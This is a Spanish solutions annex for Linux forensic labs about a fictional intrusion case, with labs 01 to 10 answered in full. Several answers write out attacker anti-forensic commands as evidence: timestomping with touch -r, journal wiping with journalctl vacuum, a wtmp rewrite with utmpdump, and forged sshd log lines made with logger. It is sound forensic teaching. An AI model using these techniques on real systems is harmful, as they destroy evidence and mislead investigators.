# Forense Linux a fondo: soluciones de los laboratorios del caso Pegaso

Soluciones comentadas de los 25 laboratorios de `Pegaso_laboratorios.zip`. Cada laboratorio corresponde al ejercicio práctico del capítulo del mismo número del libro, y las preguntas siguen la numeración de su `LEEME.txt`.

Las respuestas no son las únicas posibles: en forense, una respuesta distinta es válida si está bien justificada con evidencias. Lo que sí debe coincidir son los hechos: horas, cuentas, ficheros e indicadores. Todas las horas están en UTC salvo que se indique otra zona.

## Índice

- Laboratorio 01. Ordenar la recogida y auditar un registro de actuaciones
- Laboratorio 02. Verificar y montar una imagen
- Laboratorio 03. El impostor en `/proc`
- Laboratorio 04. Leer los registros de adquisición
- Laboratorio 05. Leer inodos de ext4
- Laboratorio 06. La historia de un grupo de volúmenes
- Laboratorio 07. La línea temporal de srv-portal
- Laboratorio 08. Tres servidores, dos zonas y un cambio de hora
- Laboratorio 09. Campos de confianza y una rotación sospechosa
- Laboratorio 10. Tres versiones de la misma noche
- Laboratorio 11. La sesión 3911
- Laboratorio 12. El historial de deploy en srv-portal
- Laboratorio 13. Huellas y destinos
- Laboratorio 14. El registro de accesos del viernes
- Laboratorio 15. Lo que el atacante tocó y lo que no
- Laboratorio 16. Separar el grano de la paja en `/etc/systemd`
- Laboratorio 17. ¿Usuario o núcleo?
- Laboratorio 18. Reconstruir un contenedor que se borró
- Laboratorio 19. El registro, el WAL y las tuplas muertas
- Laboratorio 20. Diez anomalías
- Laboratorio 21. La memoria de srv-portal
- Laboratorio 22. Balizas y subidas
- Laboratorio 23. Cinco fuentes, tres zonas
- Laboratorio 24. Corrige este informe
- Laboratorio 25. Caso final: Frenos y Ejes del Jalón

Este anexo contiene las soluciones de los ejercicios prácticos de los capítulos 1 a 25. No son las únicas respuestas posibles: en forense, una respuesta distinta es válida si está bien justificada con evidencias. Lo que sí debe coincidir son los hechos: horas, cuentas, ficheros e indicadores.

## Laboratorio 01. Ordenar la recogida y auditar un registro de actuaciones

**1. Orden del plan.** El orden razonable es: primero, la acción 7 (pedir y congelar los registros del cortafuegos y, añadimos, los de srv-log y cualquier SIEM), porque es una llamada que no toca el servidor y protege evidencias con retención limitada. Segundo, la adquisición de la memoria de la VM, que no está en el plan y hay que añadir (con AVML desde un medio externo o con una instantánea con memoria del hipervisor). Tercero, la acción 4 modificada: capturar el estado volátil (procesos, conexiones, módulos) con herramientas de confianza y guardando la salida en un medio externo, no en `/root/estado.txt`. Cuarto, un triaje en vivo (UAC) a un medio externo. Quinto, la acción 5: apagar y copiar el disco desde Proxmox, calculando el hash. Se eliminan la acción 1 (ver respuesta 2), la 2 (matar y borrar destruye la evidencia principal y alerta al atacante), la 3 (instalar paquetes modifica el disco y rkhunter puede ejecutarse más tarde sobre la imagen) y la 6 se aplaza hasta después de la adquisición y del análisis de cómo entró el atacante, porque redesplegar el portal sin corregir la vulnerabilidad lo deja igual de expuesto.

**2. Daño del paso 1.** `cp -r` sin opciones no conserva las marcas de tiempo ni los propietarios de las copias, de modo que las copias no sirven como evidencia de fechas; además escribe varios cientos de megas en el mismo sistema de ficheros, sobrescribiendo espacio no asignado que puede contener ficheros borrados por el atacante (el `auth.log` truncado, la webshell borrada). Modifica también la marca de acceso de los originales si el montaje no usa `noatime` o `relatime` no la protege.

**3. Registros del cortafuegos.** Son poco volátiles en el sentido de que no desaparecen al apagar un servidor, pero tienen una retención limitada (a menudo días) y su rotación es automática. Además, son externos al alcance del atacante, que es root en los servidores: pueden ser la única fuente fiable. Pedirlos no modifica nada y cuesta una llamada.

**4. Defectos del registro de Pilar.** a) Las horas no indican zona horaria ni fecha. b) No figura quién ejecuta cada acción ni con qué usuario ni desde dónde (consola, SSH). c) No hay motivo de cada acción. d) Los resultados son vagos («sale el raro», «nada raro», «ver captura») y no guardan la salida. e) No consta dónde se guardaron las salidas ni sus hashes. f) Se usan binarios del sistema comprometido sin advertirlo. g) Falta una hora en la segunda línea de srv-mes y la consulta está partida. h) El hash está truncado. i) No se registra el impacto de cada acción (por ejemplo, `file` y `sha256sum` actualizan la marca de acceso del implante si el montaje lo permite).

**5. Hora del registro.** No se sabe. Hay que preguntar a Pilar qué reloj usó (el de su portátil, el del servidor, el del móvil) y comprobar la zona de ese reloj. El 29/03/2027 Zaragoza estaba en CEST (UTC+2), así que 10:41 local serían las 08:41 UTC. Es coherente con la llamada a Faro a las 08:15 UTC: si fuera UTC, Pilar habría empezado después de la llamada en la que Clara pidió no tocar nada.

**6. «Nada raro».** `ss` es un binario del sistema y lee `/proc`; si el atacante tiene un rootkit de usuario (biblioteca precargada) o de núcleo, la salida puede ocultar conexiones o procesos. La anotación correcta es el hecho: «la salida de `ss -tanp` del sistema no muestra conexiones con direcciones externas», guardando la salida, y dejar la conclusión para cuando se contraste con la memoria o con el cortafuegos. En el caso, srv-plm tenía un rootkit de usuario y el cortafuegos mostraba un tráfico de salida masivo.

**7. Entrada corregida (ejemplo).** Fecha y hora: 29/03/2027 09:20 UTC (11:20 CEST según el reloj del portátil de Pilar, sincronizado con NTP). Persona: Pilar Royo. Sistema: srv-portal (VM 112 de Proxmox), sesión SSH como root desde 10.20.10.44. Acción: `sha256sum /var/tmp/.font-unix/kworkerd` con el binario del sistema. Motivo: identificar el ejecutable del proceso sospechoso para buscarlo en otros servidores. Resultado: `558f4c29d1799833e800c3c8baaa783685f88053a1c971c222eea18447e56edf`; salida copiada en el anexo de la nota. Impacto: lectura del fichero; posible actualización de su atime según opciones de montaje; orden añadida al historial de root.

## Laboratorio 02. Verificar y montar una imagen

**1. Adquisición.** Con libewf (`ewfacquire`, versión 20140816), en Linux, por Bruno Lasheras, sobre el disco físico del RAID 1 de srv-mes (un volumen lógico de la controladora PERC de 446 GiB). La nota dice que fue una adquisición en frío tras una parada ordenada: el sistema de ficheros debería estar desmontado limpiamente y el diario, vacío. Aun así, se monta con `noload`, por principio.

**2. Zona de la hora.** `ewfacquire` registra la hora del sistema en el que se ejecuta, en su zona local. Hay que comprobar la zona de la estación de Bruno (en Faro, UTC por norma, como se explica en el capítulo) y cotejarla con el registro de actuaciones. Si la estación estuviera en hora de Madrid, 22:58 serían las 20:58 UTC, lo que chocaría con la nota (parada a las 22:40 UTC).

**3. Sin SHA-256.** El formato EnCase 6 de esta versión de libewf solo guarda MD5 y SHA-1. No invalida la imagen, pero conviene calcular el SHA-256 del flujo de datos (por ejemplo, `ewfverify -d sha256` o `sha256sum` sobre `ewf1` montado con `ewfmount`) y anotarlo en la cadena de custodia. El SHA-256 de EV-06 que figura en la biblia del caso se obtuvo así.

**4. Particiones.** Partición 000: sistema EFI de 512 MiB (FAT32, cargador de arranque). Partición 001: 1 GiB, muy probablemente `/boot`. Partición 002: el resto (unos 445 GiB), el sistema raíz con los datos de PostgreSQL. En un Debian instalado con el particionado guiado sin LVM, la raíz sería la 002.

**5. Errores de `losetup`.** Primero, el desplazamiento se expresa en bytes y el analista usó sectores: debía ser 1050624 × 512 = 537919488 (y además la partición de interés es la 002, no la 001). Segundo, falta `--read-only`: el dispositivo de bucle es escribible (aunque `ewfmount` ya expone la imagen en solo lectura, la buena práctica es protegerlo en todas las capas). El montaje falla porque en ese desplazamiento no hay un sistema de ficheros válido.

**6. Órdenes correctas.**

```
# losetup --read-only --find --show --offset $((3147776*512)) /mnt/ewf/ev06/ewf1
/dev/loop3
# mount -o ro,noload,noexec,nodev,nosuid /dev/loop3 /mnt/ev06
```

**7. Si fuera LVM.** `mmls` mostraría la partición con la descripción «Linux LVM» (o «Linux filesystem» si el tipo GPT no se cambió; habría que comprobarlo con `file -s` o `blkid`, que daría `LVM2_member`). En lugar de montar, habría que crear el dispositivo de bucle de solo lectura, dejar que LVM detecte el grupo de volúmenes con `pvscan`/`vgscan`, activarlo en solo lectura con `vgchange -ay --readonly` (o `-ay` sobre un dispositivo ya de solo lectura) y montar cada volumen lógico desde `/dev/mapper`. Se ve en el capítulo 6.

## Laboratorio 03. El impostor en `/proc`

**1. Pruebas.** a) Su `exe` apunta a un fichero en disco, `/var/tmp/.font-unix/kworkerd`; un hilo del núcleo no tiene ejecutable. b) Su PPID es 1 (systemd), no 2 (`kthreadd`). c) Tiene `cmdline` con contenido (los hilos del núcleo la tienen vacía) y variables de entorno de una sesión SSH, además de descriptores abiertos a `/dev/null`, a un socket y a un fichero de bloqueo. Hay una cuarta: `ps` no lo muestra, mientras que los `kworker` auténticos sí aparecen.

**2. Hora de inicio.** 386.997.400 ticks / 100 = 3.869.974 s = 44 días, 18 h, 59 min y 34 s. Sumados a `btime` (10/02/2027 06:14:31 UTC) dan el 27/03/2027 a las 01:14:05 UTC (02:14:05 en hora de Zaragoza, CET). Es la hora a la que se instaló el implante en srv-plm.

**3. Origen.** `SSH_CLIENT=10.20.30.21 48722 22`: la sesión SSH venía de 10.20.30.21 (srv-git), puerto de origen 48722, al puerto 22 de srv-plm. `USER=root` y `HOME=/root` indican que la shell era de root; como la sesión entró por SSH, lo más probable es que alguien entrara con otra cuenta y se hiciera root con `sudo -i` o `su -`, conservando `SSH_CLIENT`. Habrá que confirmarlo en `/var/log/secure` (capítulo 10).

**4. `INVOCATION_ID`.** systemd asigna un identificador de invocación a cada arranque de una unidad y lo exporta a sus procesos. El proceso 41891 lo lanzó un servicio de systemd: hay una persistencia. Buscarías qué unidad tiene esa invocación (`journalctl _SYSTEMD_INVOCATION_ID=7f3c09a1d2b54e8c9a6f01b3e2d47c58` en vivo, o el campo en el journal de la imagen) y los ficheros `.service` que ejecuten `/var/tmp/.font-unix/kworkerd` (capítulo 16: `dnf-makecache-helper.service`).

**5. `/proc/net/tcp`.** Línea 0: 0.0.0.0:22, estado 0A (LISTEN): sshd escuchando. Línea 7: local 10.20.30.40:22, remota `2C0A140A` → 10.20.10.44, puerto `D2F0` = 54000, establecida: una sesión SSH entrante a srv-plm desde 10.20.10.44; por el registro del capítulo 1, es el puesto de Pilar Royo, desde el que se trabajó esa mañana. Línea 9: local 10.20.30.40:52814 (`CE4E`), remota 198.51.100.61:443, establecida, inodo 4410915, que coincide con el descriptor 3 del PID 41877: es la conexión del implante con su C2. Línea 11: 10.20.30.40:47266 (`B8A2`) a 198.51.100.61:443, inodo 4411734: otra conexión al C2, probablemente del proceso 41891.

**6. Hipótesis.** a) `ps` ha sido sustituido por una versión modificada (rootkit binario): se comprueba con el hash de `/usr/bin/ps` frente al del paquete (`rpm -V procps-ng`, capítulo 15). b) `ps` es el auténtico, pero una biblioteca precargada (`/etc/ld.so.preload` o `LD_PRELOAD`) intercepta `readdir()` y oculta esas entradas de `/proc`: se comprueba leyendo `/etc/ld.so.preload` con BusyBox, revisando `/proc/self/maps` de un proceso dinámico, o ejecutando `ps` con un enlazador limpio. Una tercera hipótesis, un rootkit de núcleo, se descarta en parte porque BusyBox sí ve los PID en `/proc` (un rootkit de núcleo que ocultara procesos los quitaría también de ahí). En el caso, era la b.

**7. Fichero de bloqueo.** `/dev/shm` es un tmpfs: vive en memoria y desaparece al reiniciar. Su contenido (puede incluir el PID, configuración o un identificador de la víctima) solo se puede recoger en vivo o desde el volcado de RAM.

## Laboratorio 04. Leer los registros de adquisición

**1. Duración y tamaño.** De las 14:52:07 a las 14:58:41 UTC: 6 minutos y 34 segundos (algo menos, porque la primera hora se tomó antes de lanzar AVML). El fichero ocupa 4.402.341.888 bytes (unos 4,1 GiB) frente a 16 GB de RAM porque `--compress` comprime cada bloque con Snappy: las páginas libres o llenas de ceros se comprimen casi por completo.

**2. BusyBox del kit.** El `sha256sum` de srv-portal es un binario dinámico del sistema comprometido: podría estar sustituido o afectado por una biblioteca precargada. El del kit es estático, de hash conocido y procede de un medio de solo lectura.

**3. Datos del núcleo.** Hace falta la versión exacta (`6.8.0-57-generic`, compilación `#59-Ubuntu`) para localizar o generar la tabla de símbolos. `uname -a` está en la salida. Bruno recogió además `/boot/config-6.8.0-57-generic` y `/boot/System.map-6.8.0-57-generic`; para generar el ISF con `dwarf2json` necesitará también el núcleo con información de depuración (paquete `linux-image-unsigned-6.8.0-57-generic-dbgsym`), que se descarga del repositorio de símbolos de Ubuntu en la estación, no en el servidor.

**4. `hof`.** `dc3dd` calcula el SHA-256 de los datos que lee del dispositivo durante la copia y, al terminar, relee el fichero de salida y calcula su hash; `[ok]` indica que coinciden, es decir, que lo escrito en el disco externo es exactamente lo que se leyó. Una segunda lectura del volumen con el servidor en marcha daría otro hash, porque el sistema de ficheros sigue cambiando (registros, journal, ficheros temporales). No invalida la evidencia: el hash demuestra que la copia no ha cambiado desde que se hizo, y el registro de actuaciones documenta que fue una adquisición en caliente.

**5. Lo que queda fuera.** Todo el contenido de la bóveda salvo `PEGASO` (solo metadatos en el bodyfile), el espacio no asignado de los sistemas de ficheros de la bóveda y el espacio libre de los grupos de volúmenes. Si el atacante hubiera dejado o borrado ficheros en otros directorios de la bóveda, o en el espacio libre de `vg_plm`, no se podrían recuperar: afecta a P6 y P7 (qué más se llevó o tocó). Los ficheros temporales del atacante, en cambio, estaban en `/var/cache/dnf` (en `lv_var`), que sí se copió.

**6. `ctime`.** La hora de cambio del inodo la fija el núcleo cada vez que cambian los metadatos del inodo, y al crear un fichero nuevo en el destino se pone la hora de la copia. Ninguna llamada al sistema permite establecerla a voluntad (solo cambiando el reloj del sistema o escribiendo directamente en el dispositivo). La de creación (`crtime`/`btime`) tampoco se conserva.

**7. Swap.** AVML no recoge la memoria paginada al disco. En un servidor con 64 GB y procesos grandes, parte de la memoria del implante, de shells o de `tar` puede estar en la swap. Además, la swap puede contener fragmentos de memoria de días anteriores.

## Laboratorio 05. Leer inodos de ext4

**1. A y B.** El atacante ejecutó `touch -r /bin/ls /var/tmp/.font-unix/kworkerd` (en Ubuntu, `/bin` es un enlace a `/usr/bin`), que copia el `atime` y el `mtime` de `ls` al implante, nanosegundos incluidos. Lo hizo el 28/03/2027 a las 02:18:44 UTC, la hora del `ctime` de A, que el núcleo fijó en el momento del cambio. El `atime` de A coincide con el de referencia porque `touch -r` también lo copia (el de `ls` fue actualizado después, el 29/03, cuando alguien ejecutó `ls`).

**2. B.** `ls` se instaló con el sistema el 11/06/2025 (su `crtime` y `ctime`), a partir de un paquete de coreutils construido el 05/04/2024: dpkg conserva en los ficheros el `mtime` que traen dentro del paquete, con nanosegundos a cero porque el formato tar del paquete guarda segundos. No es sospechoso: es el patrón de todos los ficheros de paquetes.

**3. C.** El fichero se creó y escribió a las 21:41:03 (contenido de 92 bytes) y a las 21:41:09 se cambiaron sus metadatos sin tocar el contenido. Los indicadores muestran `Immutable`: el atacante ejecutó `chattr +i` seis segundos después de crearlo, y poner un atributo modifica el inodo (`ctime`), no el contenido.

**4. D.** El fichero existía desde la instalación (2025). El 26/03/2027 a las 21:39:40 alguien escribió en él: probablemente añadió una línea con `echo ... >> authorized_keys`, que abre el fichero para añadir y actualiza `mtime` y `ctime` sin crear un inodo nuevo (por eso el `crtime` no cambia). Cuatro segundos después, a las 21:39:44, alguien leyó el fichero: con `relatime`, la lectura actualiza el `atime` porque el anterior era más antiguo que el nuevo `mtime`. Es el gesto típico de comprobar con `cat` que la clave ha quedado bien. Hay que leer el contenido: 197 bytes caben en una clave ed25519 con un comentario largo, de modo que puede que el fichero estuviera vacío antes.

**5. E.** No es indicio de manipulación. La agencia desplegó el portal con `rsync -a`, que conserva el `mtime` del origen (20/11/2025, guardado sin nanosegundos por el sistema de origen o por el empaquetado) y crea un inodo nuevo en el destino con `crtime` y `ctime` del despliegue (19/01/2026). Todos los ficheros del portal mostrarán el mismo patrón y el mismo `crtime`; un fichero que no lo siga en ese árbol sí sería sospechoso.

**6. Atime de C.** El demonio `cron` lee los ficheros de `/etc/cron.d` cuando cambian o periódicamente, y ejecuta lo que toca cada media hora (la línea era `*/30`). A las 15:00:01 del lunes, la orden programada se ejecutó y, para ello, cron había releído el fichero. También podría ser la recogida de UAC, pero en srv-portal se lanzó más tarde; por la hora exacta de minuto redondo y un segundo, lo más probable es cron. El servidor se aisló a las 19:00, así que seguía en marcha.

**7. Orden.** 26/03 21:36:50 creación del implante (A). 21:39:40 modificación de `authorized_keys` de root (D). 21:41:03 creación de la tarea de cron (C), 21:41:09 inmutable. 28/03 02:18:44 falsificación de las fechas del implante (A).

## Laboratorio 06. La historia de un grupo de volúmenes

**1. Pilar.** El 12/11/2026, a las 21:04 UTC, creó una instantánea de 10 GB de `lv_root` llamada `snap_root_upd` y la borró a las 21:47: el patrón de una actualización del sistema con punto de vuelta atrás. El 10/02/2027 repitió el procedimiento: instantánea a las 06:02:55 (fichero 00040, creado antes del `lvcreate`) y borrado a las 06:40:02 (fichero 00041, creado antes del `lvremove`). Cada fichero de archivo guarda el estado anterior a un cambio, así que 00040 y 00041 son las dos mitades de la misma operación. Los ficheros de 2.689 bytes son más grandes porque describen el grupo con la instantánea incluida.

**2. Hora.** `creation_time` = 1806110373 es una marca Unix: 27/03/2027 01:19:33 UTC. El comentario la muestra en la hora local de srv-plm (Europe/Madrid, que ese sábado estaba en CET, UTC+1): 02:19:33. El `mtime` del fichero, mostrado por `stat` en una estación en UTC, es 01:19:33 UTC. Ambas son la misma hora; la correcta en UTC es 01:19:33.

**3. Tamaños.** `extent_size` = 8192 sectores × 512 = 4 MiB. Antes: un segmento de 10.240 extents = 40 GiB, lo que dijo Pilar. Después: 10.240 + 15.360 = 25.600 extents = 100 GiB. La ampliación fue de 15.360 × 4 MiB = 60 GiB.

**4. Dos segmentos.** Al ampliar, LVM tomó extents libres del grupo que no eran contiguos a los del segmento original (detrás de `lv_var` estaba `lv_swap` o espacio ya usado), así que el volumen quedó formado por dos rangos de extents: el original y el añadido.

**5. `.mk`.** En XFS, un directorio pequeño se guarda en formato *shortform* dentro del propio inodo; `core.size = 6` es el tamaño de la cabecera de un directorio *shortform* sin entradas (más las implícitas `.` y `..`), y `nextents = 0` confirma que no tiene bloques. Está vacío: es el estado tras el `rm` de su contenido a las 07:55:12. Como al pasar de *shortform* a formato de bloque y volver los nombres pueden quedar en bloques ya liberados, los nombres `pg.tzst.aa`–`at` del relato se encontraron en un bloque de directorio liberado, no en el inodo.

**6. Inodo 1610613121.** Modo 0, tamaño 0 y sin extensiones: es un inodo liberado. Se creó a las 01:20:15, cuatro segundos después que `.mk` y con el número consecutivo, y se liberó a las 07:55:12, el mismo segundo en que se vació `.mk`: casi seguro, el primero de los trozos. El nombre no está en el inodo (en XFS, como en ext4, el nombre vive en el directorio).

**7. Tiempos.** Ampliación 01:19:33 → creación de `.mk` 01:20:11: 38 segundos. Creación 01:20:11 → vaciado 07:55:12: 6 h 35 min 1 s.

**8. 10 de febrero.** En el capítulo 3, `btime` de srv-plm era el 10/02/2027 a las 06:14:31 UTC: el servidor arrancó ese día, entre la creación de la instantánea (06:02:55) y su borrado (06:40:02). Encaja con una actualización con reinicio: instantánea, actualizar, reiniciar, comprobar y borrar la instantánea.

## Laboratorio 07. La línea temporal de srv-portal

**1. 21:14:07.** Se creó la webshell `cert_calidad_0326.pdf.php` (2.311 bytes, propietario 33, `www-data`): el usuario del servidor web escribió el fichero, es decir, se subió a través del portal. El directorio `03` cambia `mtime` y `ctime` porque se le añadió una entrada.

**2. `db.php`.** Que el fichero se leyó a las 21:24:18 (con `relatime`, porque el `atime` anterior era más antiguo que un día o que el `mtime`). No dice quién lo leyó ni qué proceso, aunque el contexto (webshell activa, propietario 33) apunta a la webshell. Tampoco garantiza que fuera la única lectura: lecturas posteriores en las 24 horas siguientes no actualizarían el `atime`.

**3. `.hushlogin` y `.bashrc`.** Son los ficheros que lee un inicio de sesión interactivo de deploy: `login`/`sshd` comprueba `.hushlogin` y bash lee `.bashrc` al arrancar la shell. Indican un inicio de sesión de deploy a las 21:31:22. Hay que buscar en los registros de autenticación (`auth.log`, journal, srv-log) un `Accepted ... for deploy` en ese segundo y su IP de origen.

**4. Solo `b`.** Porque su `mtime` y `atime` actuales son de 2024 (falsificados) y su `ctime` es del domingo: la única marca que sigue indicando el viernes es el nacimiento. Por eso el implante aparece tres veces en la línea temporal: 2024 (`ma..`), viernes (`...b`) y domingo (`..c.`).

**5. 21:52–21:53.** El intruso leyó la configuración SSH de deploy (`.ssh/config`, alias y claves para otros servidores), su `known_hosts` (a qué equipos se ha conectado) y su `.bash_history` (qué órdenes ejecuta, incluidas conexiones SSH). Buscaba adónde saltar desde srv-portal usando las credenciales de deploy.

**6. Domingo.** 02:11:05: borrado de la webshell (cambian el directorio `03` y el `ctime` del inodo, que queda como borrado). 02:12:40: cambio en el directorio del journal persistente: `journalctl --rotate` y `--vacuum-time=1s` crean y borran ficheros `.journal`. 02:13:02: `auth.log` pasa a tamaño 0 con cambio de `mtime` y `ctime`: se truncó. 02:15:30: `wtmp` se reescribe (tamaño 41.472, múltiplo de 384 bytes por registro = 108 registros): manipulación de los registros de sesiones. 02:18:44: *timestomping* del implante.

**7. Webshell borrada.** `fls -m` incluye en el bodyfile las entradas borradas cuyo nombre sigue en el directorio y cuyo inodo conserva metadatos. ext4 pone a cero las extensiones, pero en este caso conservó en el inodo las marcas de tiempo y el tamaño; en otras versiones el tamaño aparece como 0 y habría que recurrir al diario.

**8. Tiempos.** Webshell 21:14:07 → implante 21:36:50: 22 min 43 s. Implante 26/03 21:36:50 → *timestomping* 28/03 02:18:44: 1 día, 4 h, 41 min y 54 s.

## Laboratorio 08. Tres servidores, dos zonas y un cambio de hora

**1. Conversión.** Fuente 1: lleva el desplazamiento escrito (+01:00): 26/03 21:31:22.418 UTC, 26/03 21:33:05.902 UTC y 27/03 00:12:29.551 UTC. Fuente 2: hora local sin zona; 27/03 02:05:44 es CET (antes del cambio): 01:05:44 UTC. 28/03 01:38:55 es CET (el cambio es a las 02:00 local): 00:38:55 UTC. Fuente 3: 28/03 01:40:12 CET → 00:40:12 UTC; 28/03 03:22:47 CEST (ya después del cambio) → 01:22:47 UTC; 03:53:02 CEST → 01:53:02 UTC. Fuente 4: 27/03 02:05:44 CET → 01:05:44 UTC; 02:07:10 CET → 01:07:10 UTC.

**2. Hora imposible.** El 28/03/2027 en Europa/Madrid se pasó de las 01:59:59 a las 03:00:00: las 02:31:40 locales no existieron. Hipótesis a): el reloj o la zona de srv-mes estaban mal en ese momento (zona cambiada, base de datos de zonas antigua, proceso con una variable `TZ` fija); se comprueba con las líneas vecinas, con el journal de srv-mes (que guarda UTC) y con `/etc/localtime` de la imagen. Hipótesis b): la línea no la generó srv-mes; syslog por red no autentica al emisor y el nombre del equipo es texto que pone quien envía, así que cualquier equipo podría inyectarla; se comprueba con la IP de origen que registre el servidor central (`fromhost-ip`) si la guarda, con el journal de srv-mes (si no existe el evento con PID 2302, no salió de allí) y con la secuencia de PID.

**3. Sesión de deploy.** De 21:31:22 UTC del 26/03 a 00:12:29 UTC del 27/03: 2 h 41 min 7 s.

**4. Segunda sesión de root en srv-mes.** De 01:22:47 a 01:53:02 UTC: 30 min 15 s. (Si se restara una hora fija a ambas, saldría lo mismo porque las dos son CEST; el error aparece al comparar con la primera sesión.)

**5. Segundo acceso a srv-plm.** 28/03 00:38:55 UTC, desde srv-git (10.20.30.21). Un minuto y diecisiete segundos después, a las 00:40:12 UTC, root entra en srv-mes desde srv-plm (10.20.30.40). El atacante volvió a srv-plm por la misma vía del sábado y desde allí saltó a srv-mes.

**6. `sudo` en srv-log.** srv-plm solo reenviaba `authpriv` (o reglas concretas de `sshd`) a srv-log; en Rocky, `sudo` registra por defecto en la facilidad `authpriv`, pero la plantilla de srv-log guardaba en ficheros por programa y solo se exportaron `sshd.log`; o la regla de reenvío filtraba por programa. Hay que leer la configuración de rsyslog de srv-plm y de srv-log para saberlo. No debe interpretarse como manipulación sin más evidencia.

**7. Orden (UTC).** 26/03 21:31:22 login deploy en srv-portal; 21:33:05 sudo rsync; 27/03 00:12:29 fin de la sesión de deploy; 01:05:44 svc_ansible en srv-plm desde srv-git; 01:07:10 sudo a bash; 28/03 00:38:55 segundo acceso de svc_ansible a srv-plm; 00:40:12 root en srv-mes desde srv-plm; 01:22:47 segunda sesión de root en srv-mes; 01:53:02 cierre de esa sesión.

**8. `Oct 31 02:30:00`.** No de forma inequívoca: el 31/10/2027 la hora local de 02:00 a 02:59 se repite (primero CEST, luego CET). Necesitarías el año, la confirmación de la zona y algo que desambigüe: el orden respecto a las líneas vecinas, los PID, el journal en UTC o el servidor central con `timegenerated`.

## Laboratorio 09. Campos de confianza y una rotación sospechosa

**1. Arranque.** No. Todas las entradas llevan el mismo `_BOOT_ID` (`b=4f1a9e07...`), y el valor `m=` de la primera entrada, el tiempo monotónico en microsegundos desde el arranque, es `0x43d6a21d51e`: unos 4,66 billones de microsegundos, casi 54 días. Si el servidor hubiera arrancado el 28/03, ese valor sería de unos segundos. 54 días antes del 28/03 es el 2 de febrero, el último reinicio conocido. `--list-boots` solo puede mostrar lo que hay en los ficheros: como los anteriores se borraron, la primera entrada conservada de ese arranque es del 28/03. «Journal started» lo escribe journald cada vez que abre un fichero nuevo, no solo al arrancar.

**2. Proceso.** `journalctl` con PID 50112, UID 0 y línea de órdenes `journalctl --vacuum-time=1s`, dentro del cgroup de `systemd-tmpfiles-sync.service`, el servicio de persistencia del implante. Implica que la orden se lanzó desde un proceso hijo del implante (una shell remota), no desde una sesión SSH interactiva: el atacante operaba a través del C2.

**3. Rotación.** `journalctl --rotate` se ejecutó antes, cuando el fichero activo era el antiguo; sus mensajes, si los hubo, quedaron en ese fichero, que se archivó y fue borrado inmediatamente por el vaciado. El nuevo fichero empieza justo después.

**4. Datos borrados.** 1,4 GB de ficheros archivados (uno de ellos de 1,0 GB). En el espacio no asignado se esperan fragmentos de ficheros `.journal` con la cabecera `LPKSHHRH`, objetos de datos con cadenas `MESSAGE=`, `_COMM=`, etc., que se pueden tallar o buscar con `grep -a`. En el caso se recuperaron 31.000 entradas.

**5. Entrada del lunes.** No es un inicio de sesión. `SYSLOG_IDENTIFIER=sshd` y el texto los pone el remitente, pero los campos de confianza muestran `_COMM=logger`, `_EXE=/usr/bin/logger`, `_CMDLINE` con la orden `logger -p authpriv.info -t sshd ...` y `_SYSTEMD_UNIT=systemd-tmpfiles-sync.service`. Un inicio de sesión real tendría `_COMM=sshd` o `sshd-session` y la unidad `ssh.service`.

**6. Autor y texto.** La envió un proceso con UID 0 dentro del servicio del implante: el atacante, a través del C2, intentando dejar una pista falsa contra Pilar Royo en la mañana en que se descubrió el sabotaje. En un `auth.log` de texto se vería como `2027-03-29T09:31:55.020114+02:00 srv-portal sshd: Accepted password for pilar from 10.20.10.44 port 53318 ssh2`, indistinguible de una real salvo por la ausencia de PID entre corchetes (que `logger` también puede añadir con `--id`) y por no tener las líneas de PAM asociadas. En srv-log también aparecería, porque es `authpriv`.

**7. `i=` y `m=`.** `i=` es el número de secuencia de la entrada en el fichero (sirve para detectar huecos en la numeración); `m=` es el tiempo monotónico en microsegundos desde el arranque, que no depende del reloj de pared y permite ordenar entradas del mismo arranque aunque el reloj salte.

## Laboratorio 10. Tres versiones de la misma noche

**1. Registro que falta.** Falta el registro de tipo 7 (`USER_PROCESS`) del inicio de sesión de deploy desde 198.51.100.73, con PID 48190 en `pts/0`, el 26/03 a las 21:31:22 UTC. Lo prueban: a) el registro de tipo 8 huérfano con PID 48190 del 27/03 a las 00:12:29; b) `lastlog`, que da como último acceso de deploy el 26/03 a las 21:31:22 desde 198.51.100.73 en `pts/0`; c) srv-log (capítulo 8), con el `Accepted password for deploy` de `sshd[48190]`. Una cuarta, el journal recuperado del espacio no asignado.

**2. Duración.** De 21:31:22 a 00:12:29 UTC: 2 h 41 min 7 s.

**3. Por qué el tipo 7.** El atacante filtró por su usuario o su IP (`grep -v deploy` o `grep -v 198.51.100.73` sobre la salida de `utmpdump`), y los registros de tipo 8 no tienen ni usuario ni IP. La línea temporal del capítulo 7 muestra la reescritura de `wtmp` el 28/03 a las 02:15:30: encaja con `utmpdump wtmp > x; grep -v ...; utmpdump -r < x > wtmp`, que reescribe el fichero (cambian `mtime` y `ctime`).

**4. `btmp`.** La IP 198.51.100.73 no tiene ningún intento fallido: entró a la primera, luego conocía la contraseña (la obtuvo de `db.php`, leído a las 21:24:18). Los 311 intentos contra deploy proceden de otras IP y son ruido de bots que prueban nombres de usuario habituales; el último, a las 19:02:51 del mismo viernes, no tiene relación demostrada. Demuestran, eso sí, que la cuenta era objetivo de ataques automáticos con SSH abierto a Internet.

**5. Sesiones en srv-git.** Las de siete segundos (212, 213) son el patrón de un proceso automático: el script de despliegue del portal, que se conecta, ejecuta una orden (un `git pull` o similar) y sale, a horas de oficina. Las 215 y 216 son interactivas, de madrugada y largas: el atacante.

**6. ID 214.** Los identificadores de una tabla SQLite con autoincremento no se reutilizan; un hueco indica que se insertó una fila y después se borró (o que una inserción falló en una transacción revertida). Hay que comprobarlo: buscar la fila en las páginas libres del fichero, en el `-wal` o `-journal` si existen, y cotejar con el journal de srv-git (inicios de sesión de `sshd` entre el 25 y el 27). En el caso, el journal mostró un intento de inicio de sesión de Pilar del 26/03 por la mañana que falló durante la apertura de la sesión; no tenía relación con el ataque. Es una buena lección: un hueco es una pregunta, no una conclusión.

**7. Sesión de pilar del lunes.** Es posterior al descubrimiento y coincide con la jornada de respuesta (Pilar revisando servidores desde su puesto, 10.20.10.44). No es sospechosa, pero hay que documentarla como actividad de respuesta y comprobar con ella qué hizo, porque sus acciones alteran artefactos.

**8. Root sin accesos.** No. `lastlog` registra inicios de sesión (login, SSH), no cambios de usuario con `sudo` o `su`. El atacante se hizo root con `sudo rsync` desde la sesión de deploy, nunca inició sesión como root en srv-portal. (Tenía además una clave en `authorized_keys` de root, que no llegó a usar desde fuera en srv-portal.)

## Laboratorio 11. La sesión 3911

